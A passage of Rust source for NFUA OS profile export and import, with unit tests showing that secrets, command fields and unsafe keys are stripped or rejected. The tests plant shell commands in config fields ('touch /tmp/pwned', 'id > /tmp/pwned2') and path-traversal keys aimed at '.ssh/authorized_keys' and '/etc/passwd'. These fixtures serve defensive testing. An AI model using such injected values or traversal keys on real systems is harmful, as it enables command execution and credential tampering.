        let path = nfua_root.join(rel);
        if ensure_no_symlinks_under(&nfua_root, rel).is_err() {
            continue;
        }
        let Ok(mut file) = OpenOptions::new()
            .read(true)
            .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK)
            .open(&path)
        else {
            continue;
        };
        let Ok(meta) = file.metadata() else {
            continue;
        };
        if !meta.is_file() || meta.len() > MAX_PROFILE_BYTES {
            continue;
        }
        let mut raw = String::new();
        if std::io::Read::by_ref(&mut file)
            .take(MAX_PROFILE_BYTES + 1)
            .read_to_string(&mut raw)
            .is_err()
        {
            continue;
        }
        let trimmed = raw.trim();
        if trimmed.is_empty() {
            continue;
        }
        let Ok(local) = serde_json::from_str::<Value>(trimmed) else {
            continue;
        };
        // Only typed portable fields leave this computer; command fields never do.
        let Some(portable) = portable_section(rel, &local) else {
            continue;
        };
        let mut val = Value::Object(portable);
        sanitize_value_for_export(&mut val, &prefixes);
        configs.insert(rel.to_string(), val);
    }

    configs
}

/// Inspect the local NFUA OS config tree and return a live [`ProfileSummary`]
/// (zero filesystem writes; safe for UI display and read-only checks).
pub fn inspect_local_profile(config_root: &Path, home_dir: &Path) -> ProfileSummary {
    let configs = collect_configs(config_root, home_dir);
    summarize_configs(&configs, "", SCHEMA_VERSION)
}

/// Export all allowlisted NFUA OS personality configs under `<config_root>/nfua/`
/// into a single sanitized portable JSON profile at `out_path`.
///
/// Writing a file is a change on disk, so read-only mode refuses it.
pub fn export_profile_from(
    config_root: &Path,
    home_dir: &Path,
    out_path: &Path,
) -> Result<ProfileSummary, String> {
    safety::require()?;
    write_profile_export(config_root, home_dir, out_path)
}

fn write_profile_export(
    config_root: &Path,
    home_dir: &Path,
    out_path: &Path,
) -> Result<ProfileSummary, String> {
    safety::check_write(out_path)?;
    if out_path.is_dir() {
        return Err(format!(
            "export destination is a directory: {}",
            out_path.display()
        ));
    }
    if let Ok(meta) = fs::symlink_metadata(out_path) {
        if meta.file_type().is_symlink() {
            return Err(format!(
                "refusing to write profile through symlink: {}",
                out_path.display()
            ));
        }
    }

    let configs = collect_configs(config_root, home_dir);
    let exported_at = fmt_util::fmt_iso_seconds(fmt_util::now_unix());
    let summary = summarize_configs(&configs, &exported_at, SCHEMA_VERSION);
    let profile = NfuaPortableProfile {
        schema_version: SCHEMA_VERSION,
        exported_at,
        summary: summary.clone(),
        configs,
    };

    let mut text = serde_json::to_string_pretty(&profile)
        .map_err(|e| format!("serialize portable profile: {e}"))?;
    text.push('\n');
    config::atomic_write_text(out_path, &text)
        .map_err(|e| format!("write {}: {e}", out_path.display()))?;
    Ok(summary)
}

fn parse_and_validate_profile(in_path: &Path) -> Result<NfuaPortableProfile, String> {
    let mut file = OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK)
        .open(in_path)
        .map_err(|e| format!("cannot read {}: {e}", in_path.display()))?;
    let meta = file
        .metadata()
        .map_err(|e| format!("cannot read {}: {e}", in_path.display()))?;
    if !meta.is_file() {
        return Err(format!("not a regular file: {}", in_path.display()));
    }
    if meta.len() > MAX_PROFILE_BYTES {
        return Err(format!(
            "profile file {} exceeds maximum size ({} bytes)",
            in_path.display(),
            MAX_PROFILE_BYTES
        ));
    }

    let mut raw_bytes = Vec::new();
    std::io::Read::by_ref(&mut file)
        .take(MAX_PROFILE_BYTES + 1)
        .read_to_end(&mut raw_bytes)
        .map_err(|e| format!("cannot read {}: {e}", in_path.display()))?;
    if raw_bytes.len() as u64 > MAX_PROFILE_BYTES {
        return Err(format!(
            "profile file {} exceeds maximum size ({} bytes)",
            in_path.display(),
            MAX_PROFILE_BYTES
        ));
    }
    let raw = String::from_utf8(raw_bytes)
        .map_err(|e| format!("profile file {} is not valid UTF-8: {e}", in_path.display()))?;
    let root: Value = serde_json::from_str(&raw)
        .map_err(|e| format!("malformed profile JSON in {}: {e}", in_path.display()))?;
    let obj = root
        .as_object()
        .ok_or_else(|| "profile JSON root must be an object".to_string())?;

    let ver = obj
        .get("schema_version")
        .and_then(Value::as_u64)
        .ok_or_else(|| "missing or invalid schema_version".to_string())?;
    if ver != u64::from(SCHEMA_VERSION) {
        return Err(format!(
            "unsupported profile schema_version {ver} (expected {SCHEMA_VERSION})"
        ));
    }

    let exported_at = match obj.get("exported_at") {
        Some(Value::String(s)) => s.clone(),
        Some(_) => return Err("invalid exported_at field (expected string)".to_string()),
        None => String::new(),
    };

    let cfg_obj = obj
        .get("configs")
        .and_then(Value::as_object)
        .ok_or_else(|| "missing or invalid configs object".to_string())?;

    let mut configs = BTreeMap::new();
    for (k, v) in cfg_obj {
        validate_section_key(k)?;
        validate_json_strings(v)?;
        // Default-deny: only typed portable fields survive; command fields and unknown keys
        // are dropped here, before anything is shown or written.
        if let Some(portable) = portable_section(k, v) {
            configs.insert(k.clone(), Value::Object(portable));
        }
    }

    let summary = summarize_configs(&configs, &exported_at, SCHEMA_VERSION);
    Ok(NfuaPortableProfile {
        schema_version: SCHEMA_VERSION,
        exported_at,
        summary,
        configs,
    })
}

/// Inspect and validate a portable profile file without modifying anything on disk.
pub fn preview_profile(in_path: &Path) -> Result<ProfileSummary, String> {
    let profile = parse_and_validate_profile(in_path)?;
    Ok(profile.summary)
}

/// Simulate an import without touching disk, returning a JSON plan of changes.
pub fn dry_run_import_plan(
    in_path: &Path,
    config_root: &Path,
    home_dir: &Path,
) -> Result<Value, String> {
    let mut profile = parse_and_validate_profile(in_path)?;
    let nfua_root = config_root.join("nfua");
    let mut would_create: Vec<String> = Vec::new();
    let mut would_overwrite_with_bak: Vec<String> = Vec::new();

    for (rel, val) in &mut profile.configs {
        expand_value_for_import(val, home_dir);
        let dst = nfua_root.join(rel);
        if fs::symlink_metadata(&dst).is_ok() {
            would_overwrite_with_bak.push(rel.clone());
        } else {
            would_create.push(rel.clone());
        }
    }

    Ok(json!({
        "done": false,
        "dry_run": true,
        "valid": true,
        "target_config_root": nfua_root.display().to_string(),
        "target_home": home_dir.display().to_string(),
        "would_create": would_create,
        "would_overwrite_with_bak": would_overwrite_with_bak,
        "summary": profile.summary,
    }))
}

fn atomic_write_bytes(path: &Path, data: &[u8], mode: u32) -> io::Result<()> {
    let folder = path.parent().unwrap_or_else(|| Path::new("."));
    fs::create_dir_all(folder)?;
    let base = path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("cfg");
    let pid = std::process::id();
    let seq = BAK_TMP_SEQ.fetch_add(1, Ordering::Relaxed);
    let tmp = folder.join(format!(".{base}.tmp.{pid}.{seq}"));

    let res = (|| -> io::Result<()> {
        let mut f = OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o600)
            .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC)
            .open(&tmp)?;
        f.write_all(data)?;
        f.sync_all()?;
        if mode != 0o600 {
            f.set_permissions(fs::Permissions::from_mode(mode))?;
        }
        drop(f);
        fs::rename(&tmp, path)?;
        Ok(())
    })();

    if let Err(e) = res {
        let _ = fs::remove_file(&tmp);
        return Err(e);
    }
    if let Ok(dir) = File::open(folder) {
        let _ = dir.sync_all();
    }
    Ok(())
}

/// One section of an import, fully prepared before anything is written.
struct StagedSection {
    rel: String,
    dst: PathBuf,
    /// Bytes and permission bits of the file this import replaces (`None`: a new file).
    previous: Option<(Vec<u8>, u32)>,
    text: String,
    /// `<dst>.lock`, held from staging until the import is committed or rolled back.
    _lock: File,
}

fn lock_section(dst: &Path) -> Result<File, String> {
    // Same `<dst>.lock` as `nfua_common_rs::config::merge_write`.
    let lock_path = PathBuf::from(format!("{}.lock", dst.display()));
    let lock_file = OpenOptions::new()
        .read(true)
        .write(true)
        .create(true)
        .truncate(false)
        .mode(0o600)
        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC)
        .open(&lock_path)
        .map_err(|e| format!("lock {}: {e}", lock_path.display()))?;
    let lock_meta = lock_file
        .metadata()
        .map_err(|e| format!("lock {}: {e}", lock_path.display()))?;
    if !lock_meta.file_type().is_file() || lock_meta.uid() != paths::effective_uid() {
        return Err(format!("invalid lock file: {}", lock_path.display()));
    }
    if (lock_meta.permissions().mode() & 0o777) != 0o600 {
        let _ = lock_file.set_permissions(fs::Permissions::from_mode(0o600));
    }
    if unsafe { libc::flock(lock_file.as_raw_fd(), libc::LOCK_EX) } != 0 {
        return Err(format!(
            "flock {}: {}",
            lock_path.display(),
            io::Error::last_os_error()
        ));
    }
    Ok(lock_file)
}

/// Current bytes and mode of `dst`, `None` when it does not exist.
fn read_existing(dst: &Path) -> Result<Option<(Vec<u8>, u32)>, String> {
    let mut f = match OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC)
        .open(dst)
    {
        Ok(f) => f,
        Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(format!("read existing {}: {e}", dst.display())),
    };
    let meta = f
        .metadata()
        .map_err(|e| format!("read existing {}: {e}", dst.display()))?;
    if !meta.is_file() {
        return Err(format!(
            "destination exists and is not a regular file: {}",
            dst.display()
        ));
    }
    let mut bytes = Vec::new();
    std::io::Read::by_ref(&mut f)
        .take(MAX_PROFILE_BYTES + 1)
        .read_to_end(&mut bytes)
        .map_err(|e| format!("read existing {}: {e}", dst.display()))?;
    if bytes.len() as u64 > MAX_PROFILE_BYTES {
        return Err(format!("existing config is too large: {}", dst.display()));
    }
    Ok(Some((bytes, meta.permissions().mode() & 0o777)))
}

/// Write `data` to a backup next to `dst` that did not exist before: `<dst>.bak` the first time,
/// then `<dst>.bak.<stamp>` (plus `-N`). An earlier backup is never replaced.
fn write_unique_backup(dst: &Path, data: &[u8], stamp: &str) -> io::Result<PathBuf> {
    let folder = dst.parent().unwrap_or_else(|| Path::new("."));
    let base = dst.file_name().and_then(|s| s.to_str()).unwrap_or("cfg");
    let seq = BAK_TMP_SEQ.fetch_add(1, Ordering::Relaxed);
    let tmp = folder.join(format!(".{base}.bak.tmp.{}.{seq}", std::process::id()));
    let res = (|| -> io::Result<PathBuf> {
        let mut f = OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o600)
            .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC)
            .open(&tmp)?;
        f.write_all(data)?;
        f.sync_all()?;
        drop(f);
        for n in 0..1000u32 {
            let name = match n {
                0 => format!("{base}.bak"),
                1 => format!("{base}.bak.{stamp}"),
                _ => format!("{base}.bak.{stamp}-{n}"),
            };
            let cand = folder.join(name);
            // `link` never replaces an existing name, unlike `rename`.
            match fs::hard_link(&tmp, &cand) {
                Ok(()) => return Ok(cand),
                Err(e) if e.kind() == io::ErrorKind::AlreadyExists => continue,
                Err(e) => return Err(e),
            }
        }
        Err(io::Error::new(
            io::ErrorKind::AlreadyExists,
            "too many backups of this file",
        ))
    })();
    let _ = fs::remove_file(&tmp);
    if res.is_ok() {
        if let Ok(dir) = File::open(folder) {
            let _ = dir.sync_all();
        }
    }
    res
}

#[cfg(test)]
thread_local! {
    /// Test hook: make the commit of the N-th staged section fail.
    static FAIL_COMMIT_AT: std::cell::Cell<Option<usize>> = const { std::cell::Cell::new(None) };
}

fn commit_section(index: usize, st: &StagedSection) -> io::Result<()> {
    #[cfg(test)]
    if FAIL_COMMIT_AT.with(|c| c.get()) == Some(index) {
        return Err(io::Error::other("injected write failure"));
    }
    let _ = index;
    config::atomic_write_private(&st.dst, &st.text)
}

/// Put already committed sections back the way they were; returns the paths that could not be
/// restored.
fn roll_back(committed: &[StagedSection]) -> Vec<String> {
    let mut failed = Vec::new();
    for st in committed.iter().rev() {
        let res = match &st.previous {
            Some((bytes, mode)) => atomic_write_bytes(&st.dst, bytes, *mode),
            None => match fs::remove_file(&st.dst) {
                Err(e) if e.kind() != io::ErrorKind::NotFound => Err(e),
                _ => Ok(()),
            },
        };
        if res.is_err() {
            failed.push(st.dst.display().to_string());
        }
    }
    failed
}

/// Validate and import a portable profile into `<config_root>/nfua/`, expanding `~/` to
/// `home_dir`.
///
/// All or nothing: every section is locked, read and prepared first, then a fresh backup of
/// each file about to change is written (an earlier backup is never replaced), and only then
/// are the sections written. If any write fails, the sections already written are put back
/// and the new backups are removed. Command fields and unknown keys keep their local values.
pub fn import_profile_into(
    in_path: &Path,
    config_root: &Path,
    home_dir: &Path,
) -> Result<ProfileImportReport, String> {
    let profile = parse_and_validate_profile(in_path)?;
    let nfua_root = config_root.join("nfua");

    // Pre-flight checks before writing anything.
    safety::check_write(&nfua_root)?;
    for rel in profile.configs.keys() {
        ensure_no_symlinks_under(&nfua_root, rel)?;
        let dst = nfua_root.join(rel);
        safety::check_write(&dst)?;
        if let Ok(meta) = fs::symlink_metadata(&dst) {
            if !meta.is_file() {
                return Err(format!(
                    "destination exists and is not a regular file: {}",
                    dst.display()
                ));
            }
        }
    }

    fs::create_dir_all(&nfua_root)
        .map_err(|e| format!("create {}: {e}", nfua_root.display()))?;

    // 1. Stage: lock, read the current file, build the merged result.
    let mut staged: Vec<StagedSection> = Vec::new();
    for (rel, val) in &profile.configs {
        let dst = nfua_root.join(rel);
        if let Some(parent) = dst.parent() {
            paths::create_dir_0700(parent)
                .map_err(|e| format!("create {}: {e}", parent.display()))?;
        }
        ensure_no_symlinks_under(&nfua_root, rel)?;
        let lock = lock_section(&dst)?;
        let previous = read_existing(&dst)?;
        let local: Option<Value> = previous
            .as_ref()
            .and_then(|(b, _)| serde_json::from_slice(b).ok());
        let mut portable = val.clone();
        expand_value_for_import(&mut portable, home_dir);
        let Value::Object(portable) = portable else {
            continue;
        };
        let merged = merged_section(rel, local.as_ref(), portable);
        let mut text = serde_json::to_string_pretty(&Value::Object(merged))
            .map_err(|e| format!("serialize {rel}: {e}"))?;
        text.push('\n');
        staged.push(StagedSection {
            rel: rel.clone(),
            dst,
            previous,
            text,
            _lock: lock,
        });
    }

    // 2. Backups of everything about to change.
    let stamp = fmt_util::format_stamp(None);
    let mut backed_up_sections = Vec::new();
    let mut backup_paths: Vec<PathBuf> = Vec::new();
    for st in &staged {
        let Some((bytes, _)) = &st.previous else {
            continue;
        };
        match write_unique_backup(&st.dst, bytes, &stamp) {
            Ok(p) => {
                backed_up_sections.push(st.rel.clone());
                backup_paths.push(p);
            }
            Err(e) => {
                for p in &backup_paths {
                    let _ = fs::remove_file(p);
                }
                return Err(format!("write backup of {}: {e}", st.dst.display()));
            }
        }
    }

    // 3. Commit; on the first failure put everything back.
    for (i, st) in staged.iter().enumerate() {
        if let Err(e) = commit_section(i, st) {
            let not_restored = roll_back(&staged[..i]);
            let mut msg = format!("write {}: {e}", st.dst.display());
            if not_restored.is_empty() {
                for p in &backup_paths {
                    let _ = fs::remove_file(p);
                }
                msg.push_str("; nothing was changed");
            } else {
                msg.push_str(&format!(
                    "; could not put back {} (backups kept next to them)",
                    not_restored.join(", ")
                ));
            }
            return Err(msg);
        }
    }

    let applied_sections: Vec<String> = staged.iter().map(|st| st.rel.clone()).collect();
    drop(staged);
    let imported_at = fmt_util::fmt_iso_seconds(fmt_util::now_unix());
    let applied_count = applied_sections.len();

    Ok(ProfileImportReport {
        schema_version: SCHEMA_VERSION,
        imported_at,
        applied_sections,
        applied_count,
        backed_up_sections,
        backup_files: backup_paths
            .iter()
            .map(|p| p.display().to_string())
            .collect(),
        reloaded_daemons: Vec::new(),
        summary: profile.summary,
    })
}

fn find_daemon_bin(applet: &str) -> Option<PathBuf> {
    let home = paths::home_dir();
    let user_cand = home.join(".local").join("bin").join(applet);
    let sys_cand = PathBuf::from("/usr/bin").join(applet);
    let kind = paths::install_kind();

    let check_path = |out: &mut Vec<PathBuf>| {
        if let Some(pv) = env::var_os("PATH") {
            for dir in env::split_paths(&pv) {
                out.push(dir.join(applet));
            }
        }
    };

    let mut cands = Vec::new();
    if kind == InstallKind::System {
        cands.push(sys_cand);
        check_path(&mut cands);
        cands.push(user_cand);
    } else {
        cands.push(user_cand);
        check_path(&mut cands);
        cands.push(sys_cand);
    }

    cands.into_iter().find(|p| p.is_file())
}

/// Send clean non-blocking `--reload` notifications to running shell daemons when
/// operating inside a live desktop session (strictly skipped under tests, harnesses,
/// agent sessions (see `agent_gate`), or without `$DISPLAY`).
pub fn notify_shell_reload() -> Vec<String> {
    if cfg!(test)
        || safety::in_harness()
        || safety::in_agent_session()
        || env::var("DISPLAY").map(|d| d.is_empty()).unwrap_or(true)
    {
        return Vec::new();
    }

    let mut reloaded = Vec::new();
    for &daemon in RELOAD_DAEMONS {
        let Some(bin) = find_daemon_bin(daemon) else {
            continue;
        };
        let mut cmd = Command::new(&bin);
        cmd.arg("--reload")
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null());
        if paths::spawn_reaped(&mut cmd).is_ok() {
            reloaded.push(daemon.to_string());
        }
    }
    reloaded
}

#[cfg(test)]
mod tests {
    use super::*;

    struct TempEnv {
        root: PathBuf,
    }

    impl TempEnv {
        fn new(tag: &str) -> Self {
            static SEQ: AtomicU64 = AtomicU64::new(1);
            let dir = env::temp_dir().join(format!(
                "nfua-profile-sync-test-{tag}-{}-{}",
                std::process::id(),
                SEQ.fetch_add(1, Ordering::Relaxed)
            ));
            let _ = fs::remove_dir_all(&dir);
            fs::create_dir_all(&dir).unwrap();
            Self { root: dir }
        }
    }

    impl Drop for TempEnv {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.root);
        }
    }

    fn write_json(path: &Path, v: &Value) {
        if let Some(p) = path.parent() {
            fs::create_dir_all(p).unwrap();
        }
        fs::write(path, serde_json::to_string_pretty(v).unwrap()).unwrap();
    }

    #[test]
    fn round_trip_export_sanitize_inspect_and_import_new_home() {
        let env = TempEnv::new("roundtrip");
        let home_a = env.root.join("home/alice");
        let cfg_a = home_a.join(".config");
        let home_b = env.root.join("home/bob");
        let cfg_b = home_b.join(".config");
        fs::create_dir_all(&cfg_a).unwrap();
        fs::create_dir_all(&cfg_b).unwrap();

        let nfua_a = cfg_a.join("nfua");
        write_json(
            &nfua_a.join("shell/theme.json"),
            &json!({
                "apps": "light",
                "shell": "light",
                "accent": "#c85a32",
                "ui_style": "modern",
                "active_preset": "warm-cream",
                "modern_colors": {
                    "canvas": "#faf5eb",
                    "card": "#fffdf8",
                    "text": "#2c241e"
                }
            }),
        );
        write_json(
            &nfua_a.join("frames/config.json"),
            &json!({"corner_radius": 12, "button_style": "modern", "title_active": "#f0e7d8"}),
        );
        write_json(
            &nfua_a.join("desktop/config.json"),
            &json!({
                "wallpaper": {
                    "mode": "picture",
                    "image": format!("{}/Pictures/cozy-cabin.png", home_a.display()),
                    "live": "aurora-silk",
                    "live_color": "accent",
                    "speed": 1.0,
                    "fps": 60
                },
                "icons": {"size": "medium", "thumbnails": true},
                "middle_click": "touch /tmp/pwned",
                "display_settings": "id > /tmp/pwned2",
                "extra_non_home": "unknown keys never travel",
                "wallpaper_history": [format!("{}2/keep-as-is.png", home_a.display())]
            }),
        );
        write_json(
            &nfua_a.join("taskbar/config.json"),
            &json!({
                "alignment": "center",
                "autohide": true,
                "tasks": {"pinned": ["nfua-explorer.desktop", format!("{}/bin/my-app", home_a.display())]},
                "clock": {"seconds": true},
                "colors": {"background": "#efe4d2"},
                "power": {"shutdown": "my-shutdown --now", "restart": "my-restart"}
            }),
        );
        write_json(
            &nfua_a.join("startmenu/config.json"),
            &json!({"layout": "modern"}),
        );
        write_json(
            &nfua_a.join("startmenu/pins.json"),
            &json!(["nfua-settings.desktop", format!("{}/Documents", home_a.display())]),
        );
        write_json(
            &nfua_a.join("wm/config.json"),
            &json!({"window_physics": "springs", "snap": true}),
        );
        write_json(&nfua_a.join("locale.json"), &json!({"locale": "uk"}));
        write_json(
            &nfua_a.join("session/keyboard.json"),
            &json!({"layouts": "us,ua", "switch": "ctrl_shift_release"}),
        );
        write_json(
            &nfua_a.join("region.json"),
            &json!({"clock": "24", "week_start": "monday"}),
        );
        write_json(
            &nfua_a.join("keybinder/bindings.json"),
            &json!([{"accel": "<Super>t", "cmd": format!("{}/scripts/term.sh", home_a.display())}]),
        );
        write_json(
            &nfua_a.join("keybinder/remaps.json"),
            &json!({"remaps": {"CAPS": "Escape"}}),
        );
        write_json(
            &nfua_a.join("session/hotkeys.json"),
            &json!([{"accel": "<Super>r", "command": "evil-cmd"}]),
        );
        write_json(
            &nfua_a.join("keybinder/config.json"),
            &json!({"enabled": true}),
        );
        write_json(
            &nfua_a.join("window-memory/spots.json"),
            &json!({"nfua-calc": {"x": 100, "y": 100, "w": 420, "h": 540}}),
        );
        write_json(
            &nfua_a.join("display-sync.json"),
            &json!({"enabled": true, "preferred": "HDMI-0"}),
        );

        // Also seed secrets & non-allowlisted files inside <config_root>/nfua/ and <home_a>
        // that MUST NEVER appear in the exported portable profile!
        write_json(
            &nfua_a.join("actioncenter/home-assistant.json"),
            &json!({"token": "super-secret-ha-token"}),
        );
        write_json(
            &nfua_a.join("taskbar/calendars.json"),
            &json!({"url": "https://private.example/secret.ics"}),
        );
        write_json(
            &nfua_a.join("backup/settings.json"),
            &json!({"target": "/mnt/secret-drive"}),
        );
        fs::create_dir_all(home_a.join(".ssh")).unwrap();
        fs::write(home_a.join(".ssh/id_ed25519"), "PRIVATE KEY MATERIAL").unwrap();

        let bundle = env.root.join("my-home.nfua-profile.json");
        let summary = write_profile_export(&cfg_a, &home_a, &bundle).expect("export");
        assert_eq!(summary.schema_version, 1);
        // theme, frames, desktop, taskbar, startmenu, wm, locale, session keyboard, region;
        // pins.json, keybinder/config.json, spots.json and display-sync.json carry nothing
        // portable and the hotkey / binding / remap sections never travel.
        assert_eq!(summary.section_count, 9, "{:?}", summary.sections);
        assert_eq!(summary.theme_name, "Warm Cream");
        assert_eq!(summary.theme_mode, "light");
        assert_eq!(summary.ui_style, "modern");
        assert_eq!(summary.language_code, "uk");
        assert_eq!(summary.language, "Ukrainian (uk)");
        assert_eq!(summary.wallpaper_mode, "picture");

        // Inspect exported bundle directly: alice's absolute $HOME must be sanitized to ~/
        // and secrets + executable command fields MUST NOT exist anywhere in the bundle text!
        let exported_text = fs::read_to_string(&bundle).unwrap();
        assert!(exported_text.contains("~/Pictures/cozy-cabin.png"));
        // Pinned taskbar entries are launched as programs: they never leave this computer.
        assert!(!exported_text.contains("my-app"));
        assert!(!exported_text.contains("nfua-explorer.desktop"));
        assert!(!exported_text.contains("my-shutdown"));
        assert!(!exported_text.contains("my-restart"));
        assert!(!exported_text.contains("unknown keys never travel"));
        assert!(!exported_text.contains("startmenu/pins.json"));
        assert!(!exported_text.contains("scripts/term.sh"));
        assert!(!exported_text.contains("middle_click"));
        assert!(!exported_text.contains("display_settings"));
        assert!(!exported_text.contains("evil-cmd"));
        assert!(!exported_text.contains("keybinder/bindings.json"));
        assert!(!exported_text.contains("keybinder/remaps.json"));
        assert!(!exported_text.contains("session/hotkeys.json"));
        assert!(
            !exported_text.contains(&format!("{}/", home_a.display())),
            "bundle must not leak absolute source home path: {exported_text}"
        );
        // Sibling path `/home/alice2/keep-as-is.png` should NOT be wrongly rewritten to `~2/...`
        assert!(exported_text.contains(&format!("{}2/keep-as-is.png", home_a.display())));
        assert!(!exported_text.contains("super-secret-ha-token"));
        assert!(!exported_text.contains("private.example"));
        assert!(!exported_text.contains("PRIVATE KEY MATERIAL"));
        assert!(!exported_text.contains("secret-drive"));

        // Preview before import
        let preview = preview_profile(&bundle).expect("preview");
        assert_eq!(preview.section_count, 9);
        assert_eq!(preview.theme_name, "Warm Cream");
        assert_eq!(preview.language_code, "uk");

        // Pre-existing config in Bob's home must get a .bak backup!
        let bob_theme = cfg_b.join("nfua/shell/theme.json");
        write_json(&bob_theme, &json!({"apps": "dark", "accent": "#0078d7"}));

        // Bob's own command fields must survive the import.
        write_json(
            &cfg_b.join("nfua/taskbar/config.json"),
            &json!({
                "alignment": "left",
                "tasks": {"pinned": ["bobs-app"]},
                "power": {"shutdown": "bob-shutdown"}
            }),
        );

        let report = import_profile_into(&bundle, &cfg_b, &home_b).expect("import");
        assert_eq!(report.applied_count, 9);
        let bob_taskbar: Value = serde_json::from_str(
            &fs::read_to_string(cfg_b.join("nfua/taskbar/config.json")).unwrap(),
        )
        .unwrap();
        assert_eq!(bob_taskbar["alignment"], "center");
        assert_eq!(bob_taskbar["tasks"]["pinned"], json!(["bobs-app"]));
        assert_eq!(bob_taskbar["power"]["shutdown"], "bob-shutdown");
        assert!(bob_taskbar["power"].get("restart").is_none());
        assert_eq!(
            report.backed_up_sections,
            vec!["shell/theme.json".to_string(), "taskbar/config.json".to_string()]
        );

        // Verify .bak holds Bob's previous config
        let bak_path = PathBuf::from(format!("{}.bak", bob_theme.display()));
        assert!(bak_path.is_file());
        let bak_val: Value = serde_json::from_str(&fs::read_to_string(&bak_path).unwrap()).unwrap();
        assert_eq!(bak_val["apps"], "dark");
        assert_eq!(bak_val["accent"], "#0078d7");

        // Verify imported theme & ~/ expansion to Bob's new $HOME!
        let bob_theme_val: Value =
            serde_json::from_str(&fs::read_to_string(&bob_theme).unwrap()).unwrap();
        assert_eq!(bob_theme_val["active_preset"], "warm-cream");
        assert_eq!(bob_theme_val["apps"], "light");

        let bob_desktop: Value = serde_json::from_str(
            &fs::read_to_string(cfg_b.join("nfua/desktop/config.json")).unwrap(),
        )
        .unwrap();
        assert_eq!(
            bob_desktop["wallpaper"]["image"],
            format!("{}/Pictures/cozy-cabin.png", home_b.display())
        );
        assert!(bob_desktop.get("middle_click").is_none());
        assert!(bob_desktop.get("display_settings").is_none());

        assert!(!cfg_b.join("nfua/startmenu/pins.json").exists());
        assert!(!cfg_b.join("nfua/keybinder/bindings.json").exists());
        assert!(!cfg_b.join("nfua/keybinder/remaps.json").exists());
        assert!(!cfg_b.join("nfua/session/hotkeys.json").exists());
    }

    #[test]
    fn rejects_path_traversal_absolute_keys_non_allowlisted_and_bad_schema() {
        let env = TempEnv::new("security");
        let cfg = env.root.join("cfg");
        let home = env.root.join("home");
        fs::create_dir_all(&cfg).unwrap();
        fs::create_dir_all(&home).unwrap();

        let bad_cases = [
            (
                "traversal",
                json!({
                    "schema_version": 1,
                    "exported_at": "2026-12-06T00:00:00Z",
                    "configs": {"../../.ssh/authorized_keys": {"k": "v"}}
                }),
            ),
            (
                "absolute_key",
                json!({
                    "schema_version": 1,
                    "exported_at": "2026-12-06T00:00:00Z",
                    "configs": {"/etc/passwd": {"k": "v"}}
                }),
            ),
            (
                "non_allowlisted_secret",
                json!({
                    "schema_version": 1,
                    "exported_at": "2026-12-06T00:00:00Z",
                    "configs": {"actioncenter/home-assistant.json": {"token": "abc"}}
                }),
            ),
            (
                "bad_schema_v2",
                json!({
                    "schema_version": 2,
                    "exported_at": "2026-12-06T00:00:00Z",
                    "configs": {"locale.json": {"locale": "uk"}}
                }),
            ),
            (
                "missing_schema",
                json!({
                    "configs": {"locale.json": {"locale": "uk"}}
                }),
            ),
        ];

        for (name, payload) in bad_cases {
            let f = env.root.join(format!("{name}.json"));
            write_json(&f, &payload);
            assert!(
                preview_profile(&f).is_err(),
                "preview_profile should reject {name}"
            );
            assert!(
                import_profile_into(&f, &cfg, &home).is_err(),
                "import_profile_into should reject {name}"
            );
        }

        // Malformed JSON
        let broken = env.root.join("broken.json");
        fs::write(&broken, "{ not valid json").unwrap();
        assert!(preview_profile(&broken).is_err());
        assert!(import_profile_into(&broken, &cfg, &home).is_err());
        assert!(!cfg.join("nfua").exists(), "rejected imports must not touch disk");
    }

    #[test]
    fn all_or_nothing_import_leaves_disk_clean_if_later_section_is_invalid() {
        let env = TempEnv::new("atomic_reject");
        let cfg = env.root.join("cfg");
        let home = env.root.join("home");
        fs::create_dir_all(&cfg).unwrap();
        fs::create_dir_all(&home).unwrap();

        let p = env.root.join("mixed.json");
        write_json(
            &p,
            &json!({
                "schema_version": 1,
                "exported_at": "2026-12-06T00:00:00Z",
                "configs": {
                    "locale.json": {"locale": "uk"},
                    "../escape.json": {"x": 1}
                }
            }),
        );
        assert!(import_profile_into(&p, &cfg, &home).is_err());
        assert!(
            !cfg.join("nfua/locale.json").exists(),
            "first valid key must NOT be written if validation fails on another key"
        );
    }

    #[test]
    fn sensitive_keys_inside_allowlisted_json_are_stripped() {
        let env = TempEnv::new("strip_secrets");
        let home = env.root.join("home/u");
        let cfg = home.join(".config");
        fs::create_dir_all(&cfg).unwrap();

        write_json(
            &cfg.join("nfua/shell/theme.json"),
            &json!({
                "apps": "dark",
                "accent": "#3898ff",
                "token": "should-never-leave",
                "oauth_token_v2": "tok-leak",
                "db_password": "pw-leak",
                "Authorization": "Bearer secret-bearer-hdr",
                "header_val": "Bearer inline-bearer-leak",
                "nested": {
                    "api_key": "should-also-strip",
                    "my_secret_box": "sec-leak",
                    "ssh_key": "key-leak",
                    "keep": "ok"
                },
                "modern_colors": {
                    "canvas": "#101010",
                    "key_num": "#202020",
                    "api_key": "map-key-leak",
                    "header": "Bearer map-value-leak"
                }
            }),
        );
        let out = env.root.join("out.json");
        write_profile_export(&cfg, &home, &out).unwrap();
        let raw = fs::read_to_string(&out).unwrap();
        assert!(!raw.contains("should-never-leave"));
        assert!(!raw.contains("should-also-strip"));
        assert!(!raw.contains("tok-leak"));
        assert!(!raw.contains("pw-leak"));
        assert!(!raw.contains("secret-bearer-hdr"));
        assert!(!raw.contains("inline-bearer-leak"));
        assert!(!raw.contains("sec-leak"));
        assert!(!raw.contains("key-leak"));
        assert!(!raw.contains("map-value-leak"));
        // Unknown keys never travel, even harmless ones.
        assert!(!raw.contains("\"keep\""));
        assert!(raw.contains("#3898ff"));
        assert!(raw.contains("#101010"));
        assert!(raw.contains("#202020"));
    }

    #[test]
    fn imported_community_profile_strips_executable_command_fields() {
        let env = TempEnv::new("strip_exec");
        let home = env.root.join("home/victim");
        let cfg = home.join(".config");
